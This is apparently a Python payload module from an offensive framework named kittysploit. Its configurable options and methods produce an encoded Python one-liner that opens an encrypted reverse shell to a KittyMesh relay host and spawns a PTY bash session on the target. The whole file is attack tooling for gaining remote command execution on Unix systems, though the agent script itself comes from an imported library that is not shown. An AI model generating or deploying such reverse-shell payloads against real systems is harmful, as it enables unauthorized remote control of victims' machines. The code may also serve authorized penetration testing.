#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from kittysploit import *

from lib.relay.kittymesh import resolve_mesh_settings
from lib.relay.payload_stub import build_relay_pty_agent_script


class Module(Payload):

    CLIENT_LANGUAGE = "python"

    __info__ = {
        "name": "Unix Command Shell, KittyMesh (via Python)",
        "description": (
            "KittyMesh agent over KittyRelay (KSRL v2 E2E + Ed25519 + PTY). "
            "Paste the ks1… token from the listener or set relay_* manually."
        ),
        "category": PayloadCategory.CMD,
        "arch": Arch.PYTHON,
        "platform": Platform.UNIX,
        "listener": "listeners/multi/kitty_mesh",
        "handler": Handler.REVERSE,
        "session_type": SessionType.SHELL,
    }

    mesh_token = OptString("", "ks1… invite from KittyMesh listener", False)
    use_saas = OptBool(False, "Use KittyRelay Cloud endpoint from KittyNet API", False)
    relay_host = OptString("127.0.0.1", "Relay hub IP or hostname", False)
    relay_port = OptPort(9000, "Relay hub port", False)
    relay_token = OptString("", "Room token (defaults to implant_id)", False, True)
    relay_psk = OptString("", "E2E pre-shared key (must match listener)", False, True)
    shell_binary = OptString("/bin/bash", "System shell binary", True)
    python_binary = OptString("python3", "Python interpreter", True)
    use_pty = OptBool(True, "Spawn shell in a PTY after relay pairing", False, True)
    encrypt = OptBool(True, "E2E encrypt relay stream", False, True)
    keepalive_interval = OptInteger(30, "Keepalive interval in seconds (0=off)", False, True)

    def _build_script(self) -> str:
        identity = self._apply_implant_identity_options()
        settings, _warn, _cloud = resolve_mesh_settings(
            mesh_token=str(self.mesh_token or ""),
            use_saas=bool(self.use_saas),
            relay_host=str(self.relay_host or "127.0.0.1"),
            relay_port=int(self.relay_port or 9000),
            relay_token=str(self.relay_token or ""),
            relay_psk=str(self.relay_psk or ""),
            encrypt=bool(self.encrypt),
            keepalive_interval=int(self.keepalive_interval or 0),
        )
        token = settings.relay_token
        if not str(self.mesh_token or "").strip():
            if not str(self.relay_token or "").strip() and identity:
                token = identity.implant_id
            elif not str(self.relay_token or "").strip():
                token = settings.relay_token
        return build_relay_pty_agent_script(
            settings.relay_host,
            int(settings.relay_port),
            token,
            shell=str(self.shell_binary),
            psk=settings.relay_psk or str(self.relay_psk or ""),
            keepalive_interval=float(settings.keepalive_interval),
            encrypt=settings.encrypt,
            use_pty=bool(self.use_pty),
            private_key_pem=identity.private_key_pem if identity else None,
        )

    def generate(self):
        script = self._build_script()
        return self._encode_python_one_liner(script, self.python_binary)